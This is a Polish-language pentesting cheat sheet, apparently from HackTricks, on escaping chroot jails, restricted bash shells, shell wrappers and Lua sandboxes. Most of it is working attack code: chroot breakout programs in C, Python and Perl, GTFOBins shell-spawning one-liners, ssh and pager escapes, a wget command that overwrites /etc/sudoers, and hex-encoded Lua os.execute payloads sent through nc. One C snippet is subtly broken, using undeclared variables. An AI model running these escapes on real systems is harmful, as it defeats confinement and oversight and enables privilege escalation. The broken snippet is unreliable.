# <span class="translation-source-anchor" id="ucieczka-z-jailów"></span><span class="translation-source-anchor" id="escaping-from-jails"></span>Ucieczka z więzień

{{#include ../../banners/hacktricks-training.md}}

## **GTFOBins**

**Szukaj w** [**https://gtfobins.github.io/**](https://gtfobins.github.io) **jeśli możesz wykonać dowolny plik binarny z właściwością „Shell”**

## <span class="translation-source-anchor" id="ucieczki-z-chroot"></span><span class="translation-source-anchor" id="chroot-escapes"></span>Ucieczki z chroota

Z [Wikipedii](https://en.wikipedia.org/wiki/Chroot#Limitations): mechanizm chroot **nie służy do ochrony** przed celowym manipulowaniem przez **uprzywilejowanych** (**root**) **użytkowników**. W większości systemów środowiska chroot nie nakładają się prawidłowo, a programy uruchomione w chroot **z odpowiednimi uprawnieniami mogą wykonać kolejny chroot, aby się wydostać**.\
Zwykle oznacza to, że aby się wydostać, musisz być użytkownikiem root wewnątrz chroota.<sup>[[4]](#references)</sup>

> [!TIP]
> **Narzędzie** [**chw00t**](https://github.com/earthquake/chw00t) stworzono, aby wykorzystać poniższe scenariusze i wydostać się z `chroot`.<sup>[[1]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="root--cwd"></span>Root + katalog roboczy

> [!WARNING]
> Jeśli jesteś użytkownikiem **root** wewnątrz chroota, **możesz się wydostać** , tworząc **kolejny chroot**. Dzieje się tak, ponieważ dwa chrooty nie mogą współistnieć (w Linuksie), więc jeśli utworzysz folder, a następnie **utworzysz nowy chroot** w tym folderze, będąc **poza nim**, znajdziesz się **poza nowym chrootem** , a zatem w systemie plików.
>
> Dzieje się tak, ponieważ chroot zwykle NIE przenosi katalogu roboczego do wskazanego miejsca, więc możesz utworzyć chroot, ale nadal znajdować się poza nim.<sup>[[4]](#references)[[5]](#references)</sup>

Zwykle wewnątrz więzienia chroot nie znajdziesz pliku binarnego `chroot`, ale **możesz skompilować, przesłać i uruchomić** plik binarny:

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("chroot-dir", 0755);
    chroot("chroot-dir");
    for(int i = 0; i < 1000; i++) {
        chdir("..");
    }
    chroot(".");
    system("/bin/bash");
}
```

</details>

<details>

<summary>Python</summary>

```python
#!/usr/bin/python
import os
os.mkdir("chroot-dir")
os.chroot("chroot-dir")
for i in range(1000):
    os.chdir("..")
os.chroot(".")
os.system("/bin/bash")
```

</details>

<details>

<summary>Perl</summary>

```perl
#!/usr/bin/perl
mkdir "chroot-dir";
chroot "chroot-dir";
foreach my $i (0..1000) {
    chdir ".."
}
chroot ".";
system("/bin/bash");
```

</details>

### <span class="translation-source-anchor" id="root--saved-fd"></span>Root + zachowany deskryptor pliku

> [!WARNING]
> Przypadek ten jest podobny do poprzedniego, ale tutaj **atakujący zapisuje deskryptor pliku bieżącego katalogu** , a następnie **tworzy chroot w nowym folderze**. Na koniec, ponieważ ma **dostęp** do tego **deskryptora pliku** **poza** chrootem, uzyskuje do niego dostęp i **wydostaje się**.<sup>[[4]](#references)[[5]](#references)</sup>

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("tmpdir", 0755);
    dir_fd = open(".", O_RDONLY);
    if(chroot("tmpdir")){
        perror("chroot");
    }
    fchdir(dir_fd);
    close(dir_fd);
    for(x = 0; x < 1000; x++) chdir("..");
    chroot(".");
}
```

</details>

### <span class="translation-source-anchor" id="root--fork--uds-unix-domain-sockets"></span>Root + fork + UDS (gniazda domeny Unix)

> [!WARNING]
> Deskryptory plików można przekazywać przez gniazda domeny Unix, więc:
>
> - Utwórz proces potomny (fork)
> - Utwórz UDS, aby proces nadrzędny i potomny mogły się komunikować
> - Uruchom chroot w procesie potomnym w innym katalogu
> - W procesie nadrzędnym utwórz deskryptor pliku (FD) katalogu znajdującego się poza chrootem nowego procesu potomnego
> - Przekaż ten FD procesowi potomnemu za pomocą UDS
> - Proces potomny wykonuje chdir do tego FD i, ponieważ znajduje się on poza jego chrootem, wydostaje się z więzienia.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="root--mount"></span>Root + montowanie

> [!WARNING]
>
> - Zamontowanie urządzenia głównego (/) w katalogu wewnątrz chroota
> - Wykonanie chroot do tego katalogu
>
> Jest to możliwe w systemie Linux.<sup>[[5]](#references)</sup>

### Root + /proc

> [!WARNING]
>
> - Zamontowanie procfs w katalogu wewnątrz chroota (jeśli nie jest jeszcze zamontowany)
> - Znajdź PID z innym wpisem root/cwd, na przykład: /proc/1/root
> - Wykonaj chroot do tego wpisu.<sup>[[4]](#references)[[5]](#references)[[7]](#references)</sup>

### Root(?) + fork

> [!WARNING]
>
> - Utwórz fork (proces potomny), wykonaj chroot do innego katalogu położonego głębiej w systemie plików i przejdź do niego za pomocą cd
> - Z procesu nadrzędnego przenieś katalog, w którym znajduje się proces potomny, do katalogu znajdującego się wcześniej w hierarchii niż chroot procesu potomnego
> - Ten proces potomny znajdzie się poza chrootem.<sup>[[5]](#references)</sup>

### ptrace

> [!WARNING]
>
> - To, czy proces może dołączyć za pomocą `ptrace`, zależy od poświadczeń, możliwości i włączonych modułów bezpieczeństwa, takich jak Yama; dlatego debugowanie procesów tego samego użytkownika może być ograniczone przez zasady systemowe.<sup>[[8]](#references)</sup>
> - Jeśli dołączenie jest dozwolone, możesz użyć ptrace, aby uzyskać dostęp do procesu i wykonać w nim kod powłoki ([zobacz ten przykład](../interesting-files-permissions/linux-capabilities.md#cap_sys_ptrace)).<sup>[[5]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="bash-jails"></span>Więzienia Bash

### <span class="translation-source-anchor" id="enumeration"></span>Rozpoznanie

Uzyskaj informacje o więzieniu:

```bash
echo $0
echo $SHELL
echo $PATH
env
export
pwd
set -o
compgen -c | sort -u
enable -a
type -a bash sh rbash ssh vi vim less more man awk find tar zip git scp script 2>/dev/null
```

### <span class="translation-source-anchor" id="modyfikowanie-path"></span><span class="translation-source-anchor" id="modify-path"></span>Modyfikacja PATH

Sprawdź, czy możesz zmodyfikować zmienną środowiskową PATH.<sup>[[2]](#references)</sup>

```bash
echo $PATH #See the path of the executables that you can use
PATH=/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin #Try to change the path
echo /home/* #List directory
```

### <span class="translation-source-anchor" id="używanie-vim"></span><span class="translation-source-anchor" id="using-vim"></span>Używanie Vima

Jeśli Vim jest dostępny, ustaw jego opcję `shell` na powłokę, którą możesz uruchomić, i wywołaj `:shell`.<sup>[[10]](#references)</sup>

```bash
:set shell=/bin/sh
:shell
```

### <span class="translation-source-anchor" id="pagers-and-help-viewers"></span>Programy stronicujące i przeglądarki pomocy

W wielu środowiskach z ograniczeniami nadal dostępne są **programy stronicujące** lub **przeglądarki pomocy** . Zwykle łatwiej je wykorzystać niż próbować odbudować `PATH`.

```bash
less /etc/hosts
!/bin/sh

man man
!/bin/sh

man '-H/bin/sh #' man
```

Jeśli dostępne jest `git`, jego opcja `--paginate` wysyła dane wyjściowe do `less` lub `$PAGER`, co jest przydatne, gdy można uciec z programu stronicującego.<sup>[[9]](#references)</sup>

```bash
PAGER='/bin/sh -c "exec sh 0<&1"' git -p help
# Or: git help config
# Then inside the pager: !/bin/sh
```

### <span class="translation-source-anchor" id="typowe-one-linery-gtfobins"></span><span class="translation-source-anchor" id="common-gtfobins-one-liners"></span>Popularne jednolinijkowe polecenia GTFOBins

Gdy już wiesz, które pliki binarne są dostępne, najpierw przetestuj oczywiste sposoby uruchamiania powłoki:

```bash
awk 'BEGIN {system("/bin/sh")}'
find . -exec /bin/sh \; -quit
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
zip /tmp/zip.zip /etc/hosts -T --unzip-command='sh -c /bin/sh'
script /dev/null -c bash
ssh localhost /bin/sh
```

Jeśli możesz jedynie **wstrzykiwać argumenty** do dozwolonego polecenia (zamiast uruchamiać je bez ograniczeń), sprawdź też **GTFOArgs**.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="tworzenie-skryptu"></span><span class="translation-source-anchor" id="create-script"></span>Utwórz skrypt

Sprawdź, czy możesz utworzyć plik wykonywalny o treści _/bin/bash_

```bash
red /bin/bash
> w wx/path #Write /bin/bash in a writable and executable path
```

### <span class="translation-source-anchor" id="uzyskaj-bash-przez-ssh"></span><span class="translation-source-anchor" id="get-bash-from-ssh"></span>Uruchom Bash przez SSH

Jeśli łączysz się przez SSH, często możesz poprosić serwer o uruchomienie **innego programu** zamiast ograniczonej powłoki logowania.<sup>[[14]](#references)</sup>

```bash
ssh -t user@<IP> bash # Get directly an interactive shell
ssh user@<IP> -t "/bin/sh"
ssh user@<IP> -t "bash --noprofile -i"
ssh user@<IP> -t "() { :; }; sh -i "
```

Jeśli `ssh` jest jednym z nielicznych lokalnie dozwolonych plików binarnych, pamiętaj, że można go też wykorzystać jako **GTFOBin**; jego opcje `LocalCommand` i `ProxyCommand` uruchamiają lokalnie skonfigurowane polecenia pomocnicze.<sup>[[14]](#references)[[15]](#references)</sup>

```bash
ssh localhost /bin/sh
ssh -o PermitLocalCommand=yes -o LocalCommand=/bin/sh localhost
ssh -o ProxyCommand=';/bin/sh 0<&2 1>&2' x
```

### <span class="translation-source-anchor" id="declare"></span>Deklaracja

W Bashu nameref przekierowuje przypisania do innej zmiennej, a dodanie elementu do `BASH_CMDS` umieszcza dane polecenie w wewnętrznej tablicy skrótów poleceń Basha.<sup>[[11]](#references)[[12]](#references)</sup>

```bash
declare -n PATH; export PATH=/bin;bash -i

BASH_CMDS[shell]=/bin/bash;shell -i
```

### Wget

Opcja `-O` programu Wget zapisuje pobraną zawartość do wskazanego pliku wyjściowego; jeśli można zapisywać pod tą ścieżką, można w ten sposób nadpisać plik, taki jak `/etc/sudoers`.<sup>[[13]](#references)</sup>

```bash
wget http://127.0.0.1:8080/sudoers -O /etc/sudoers
```

### <span class="translation-source-anchor" id="ograniczone-wrappery-shell-git-shell-rssh-lshell"></span><span class="translation-source-anchor" id="restricted-shell-wrappers-git-shell-rssh-lshell"></span>Ograniczone powłoki opakowujące (`git-shell`, `rssh`, `lshell`)

Niektóre środowiska nie uruchamiają zwykłego `rbash`, lecz **powłoki opakowujące** , takie jak `git-shell`, `rssh` lub `lshell`:

- `git-shell` akceptuje wyłącznie serwerowe polecenia Git oraz polecenia znajdujące się w `~/git-shell-commands/`. Jeśli ten katalog istnieje, uruchom `help`, aby wyświetlić dozwolone działania niestandardowe. Jeśli możesz tam **zapisywać** , każdy plik wykonywalny umieszczony w tym katalogu będzie dostępny.<sup>[[3]](#references)</sup>
- `rssh` / `lshell` zazwyczaj zezwalają wyłącznie na operacje `scp`, `sftp`, `rsync` lub operacje w stylu Git. W takich przypadkach najpierw skup się na **możliwościach zapisu plików** : prześlij `authorized_keys`, plik startowy powłoki lub skrypt pomocniczy do lokalizacji, w której można zapisywać, a następnie połącz się ponownie za pomocą `ssh -t ...`.
- Jeśli powłoka opakowująca filtruje tylko wiersz poleceń, wyświetl dostępne pliki binarne, a następnie wróć do **GTFOBins / GTFOArgs**.

### <span class="translation-source-anchor" id="inne-triki"></span><span class="translation-source-anchor" id="other-tricks"></span>Inne sztuczki

Sprawdź też:

- [**Fireshell Security — techniki ucieczki z ograniczonej powłoki systemu Linux**](https://fireshellsecurity.team/restricted-linux-shell-escaping-techniques/)
- [**SANS — ucieczka z ograniczonych powłok systemu Linux**](https://www.sans.org/blog/escaping-restricted-linux-shells)
- [**GTFOBins**](https://gtfobins.org/)
- [**GTFOArgs**](https://gtfoargs.github.io/)

**Interesująca może być również strona:**

{{#ref}}
../linux-basics/bypass-linux-restrictions/
{{#endref}}

## <span class="translation-source-anchor" id="python-jails"></span>Pułapki Pythona

Sposoby ucieczki z pułapek Pythona znajdziesz na tej stronie:


{{#ref}}
../../generic-methodologies-and-resources/python/bypass-python-sandboxes/
{{#endref}}

## <span class="translation-source-anchor" id="lua-jails"></span>Pułapki Lua

Na tej stronie znajdziesz funkcje globalne, do których masz dostęp w Lua: [https://www.gammon.com.au/scripts/doc.php?general=lua_base](https://www.gammon.com.au/scripts/doc.php?general=lua_base).<sup>[[16]](#references)</sup>

Standardowe funkcje `load`, `string.char` i `os.execute` mogą tworzyć i uruchamiać ten fragment kodu, jeśli są dostępne.<sup>[[16]](#references)</sup>

```bash
load(string.char(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))()
```

Funkcję z tabeli można też pobrać za pomocą `rawget` zamiast składni z kropką.<sup>[[16]](#references)</sup>

```bash
print(string.char(0x41, 0x42))
print(rawget(string, "char")(0x41, 0x42))
```

Użyj `pairs`, aby wyliczyć elementy tabeli biblioteki.<sup>[[16]](#references)</sup>

```bash
for k,v in pairs(string) do print(k,v) end
```

Kolejność, w jakiej `pairs` wylicza indeksy tabeli, nie jest określona, więc nie zakładaj, że konkretna funkcja pojawi się jako pierwsza. Jeśli chcesz wykonać jedną konkretną funkcję, możesz przeprowadzić atak brute force, ładując różne środowiska Lua i wywołując pierwszą funkcję biblioteki.<sup>[[16]](#references)</sup>

```bash
#In this scenario you could BF the victim that is generating a new lua environment
#for every interaction with the following line and when you are lucky
#the char function is going to be executed
for k,chr in pairs(string) do print(chr(0x6f,0x73,0x2e,0x65,0x78)) end

#This attack from a CTF can be used to try to chain the function execute from "os" library
#and "char" from string library, and the use both to execute a command
for i in seq 1000; do echo "for k1,chr in pairs(string) do for k2,exec in pairs(os) do print(k1,k2) print(exec(chr(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))) break end break end" | nc 10.10.10.10 10006 | grep -A5 "Code: char"; done
```

**Uzyskanie interaktywnej powłoki Lua**: Jeśli korzystasz z ograniczonej powłoki Lua, możesz uzyskać nową powłokę Lua (miejmy nadzieję, bez ograniczeń), wywołując `debug.debug()`, które uruchamia tryb interaktywny.<sup>[[16]](#references)</sup>

```bash
debug.debug()
```

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Chw00t: jak wydostać się z różnych rozwiązań chroot (Bucsay Balazs, prezentacja i slajdy DeepSec)](https://www.youtube.com/watch?v=UO618TeyCWo)
- [2] [Podręcznik GNU Bash — ograniczona powłoka](https://www.gnu.org/software/bash/manual/html_node/The-Restricted-Shell.html)
- [3] [git-shell – Git Documentation](https://git-scm.com/docs/git-shell)
- [4] [chroot(2) — strona podręcznika systemu Linux](https://man7.org/linux/man-pages/man2/chroot.2.html)
- [5] [chw00t — narzędzie do ucieczki z chroot](https://github.com/earthquake/chw00t)
- [6] [unix(7) — strona podręcznika systemu Linux](https://man7.org/linux/man-pages/man7/unix.7.html)
- [7] [proc_pid_root(5) — strona podręcznika systemu Linux](https://man7.org/linux/man-pages/man5/proc_pid_root.5.html)
- [8] [ptrace(2) — strona podręcznika systemu Linux](https://man7.org/linux/man-pages/man2/ptrace.2.html)
- [9] [git – Git Documentation](https://git-scm.com/docs/git)
- [10] [:shell — dokumentacja Vim](https://vimhelp.org/various.txt.html#%3Ashell)
- [11] [Wbudowane polecenia Bash – podręcznik GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Builtins.html)
- [12] [Zmienne Bash – podręcznik GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [13] [Podręcznik GNU Wget](https://www.gnu.org/software/wget/manual/wget.html)
- [14] [ssh(1) – strona podręcznika OpenBSD](https://man.openbsd.org/ssh)
- [15] [ssh_config(5) – strona podręcznika OpenBSD](https://man.openbsd.org/ssh_config)
- [16] [Podręcznik języka Lua 5.4](https://www.lua.org/manual/5.4/manual.html)
- [17] [GTFOArgs: lista wektorów wykorzystania wstrzyknięcia argumentów](https://gtfoargs.github.io/)

{{#include ../../banners/hacktricks-training.md}}
